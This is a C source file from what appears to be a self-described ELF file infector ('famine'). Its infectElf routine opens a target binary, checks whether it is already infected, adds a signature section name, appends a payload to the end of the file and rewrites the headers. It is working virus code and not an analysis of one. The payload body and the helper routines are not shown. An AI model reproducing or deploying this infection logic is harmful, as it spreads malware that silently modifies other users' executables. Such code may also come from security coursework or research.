
#include "includes/famine.h"
#include "includes/elf.h"
#include "includes/linked_list.h"
#include "includes/logger.h"
#include "includes/lib.h"
#include "includes/files/file.h"
#include "includes/logger.h"
#include "includes/types.h"

#include <linux/elf.h>
#include <stdbool.h>
#include <stddef.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/*
 * @name   rewriteHeader
 * @brief  This function rewrite the ELF header using the raw Elf32_Ehdr or
 *         Elf64_Ehdr matching the class of the t_elf structure
 * @param  stream the stream where to write the new header
 * @param  info the t_elf struct where the new header is
 * @return The number of bytes written on succes or 0 if an error happen
 */
static size_t	rewriteHeader(FILE *stream, t_elf **info)
{
	t_elf_header_raw	raw = { 0 };
	size_t				size;
	size_t				written;

	if (!stream || !*info)
		return (0);
	size = elfHeaderSize((*info)->bits);
	if (size == 0 || !writeElfHeader(&(*info)->header, (*info)->bits, &raw))
	{
		writeLog(craftLog("Failed to serialize the ELF header"), LOG_ERROR);
		return (0);
	}
	if (fseek(stream, 0, SEEK_SET) != 0)
	{
		writeLog(craftLog("Failed to go at the beginning of the file"), LOG_ERROR);
		return (0);
	}
	written = fwrite(&raw, sizeof(char), size, stream);
	if (ferror(stream) || written != size)
	{
		writeLog(craftLog("Failed to write the new ELF header to the file"), LOG_ERROR);
		return (0);
	}
	return (written);
}

static bool	init_infection(FILE *stream, t_elf **info)
{
	t_elf_header_raw	raw = { 0 };
	size_t				hdr_size;
	size_t				shdr_size;
	size_t				phdr_size;
	size_t				readed;
	bool				error = false;

	if (!stream || !*info)
		return (false);
	hdr_size = elfHeaderSize((*info)->bits);
	shdr_size = elfSectionHeaderSize((*info)->bits);
	phdr_size = elfProgramHeaderSize((*info)->bits);
	if (hdr_size == 0)
		return (false);

	// Reading the ELF header
	readed = freadFromBeginning(stream, 0, hdr_size, &raw, &error);
	if (error || readed != hdr_size)
	{
		writeLog(craftLog("Failed to read the ELF header"), LOG_ERROR);
		return (false);
	}
	if (!readElfHeader(&raw, (*info)->bits, &(*info)->header))
		return (false);

	// Check the ELF magic and that the class matches the detected one
	if ((*info)->header.e_ident[EI_MAG0] != ELFMAG0
		|| (*info)->header.e_ident[EI_MAG1] != ELFMAG1
		|| (*info)->header.e_ident[EI_MAG2] != ELFMAG2
		|| (*info)->header.e_ident[EI_MAG3] != ELFMAG3
		|| ((*info)->bits == 32 && (*info)->header.e_ident[EI_CLASS] != ELFCLASS32)
		|| ((*info)->bits == 64 && (*info)->header.e_ident[EI_CLASS] != ELFCLASS64))
	{
		writeLog(craftLog("Invalid ELF header"), LOG_ERROR);
		return (false);
	}
	if ((size_t)(*info)->header.e_shentsize != shdr_size
		|| (size_t)(*info)->header.e_phentsize != phdr_size)
	{
		writeLog(craftLog("Unexpected ELF header table entry size"), LOG_ERROR);
		return (false);
	}
	if ((*info)->header.e_shnum == 0 || (*info)->header.e_phnum == 0
		|| (*info)->header.e_shstrndx == 0
		|| (*info)->header.e_shstrndx >= (*info)->header.e_shnum)
	{
		writeLog(craftLog("Missing or invalid ELF header table"), LOG_ERROR);
		return (false);
	}

	// Reading the ELF section header table
	(*info)->section_header = readHeaderTable(stream, shdr_size,
			(*info)->header.e_shnum, (*info)->header.e_shoff);
	if (!(*info)->section_header)
		return (false);

	// Reading the ELF program header table
	(*info)->program_header = readHeaderTable(stream, phdr_size,
			(*info)->header.e_phnum, (*info)->header.e_phoff);
	if (!(*info)->program_header)
		return (false);
	return (true);
}

void	infectElf(FILE *stream, t_file *file)
{
	t_elf	*st;

	if (!file || !file->info)
		return ;
	st = file->info;

	// Get every information from the file
	if (!init_infection(stream, &st))
		goto epilogue;
	// Check if we have to infect the file
	if (checkInfectionElf(stream, &st))
		goto epilogue;
	writeLog(craftLog("Infecting %s", file->filepath), LOG_INFO);
	// Add our new section name on the .shstrtab section
	if (!appendToshstr(stream, SIGNATURE, &st))
		goto epilogue;
	// Write our payload at the end of the file
	if (!writePayload(stream, &st))
		goto epilogue;
	// Write the updated .shstrtab
	if (!rewriteshtab(stream, &st))
		goto epilogue;
	// Write the new section header
	if (!rewriteHeader(stream, &st))
		goto epilogue;

	// Destroy every file information gettered
	epilogue:
		if (st->program_header)
			destroyList(&st->program_header);
		if (st->section_header)
			destroyList(&st->section_header);
	return;
}
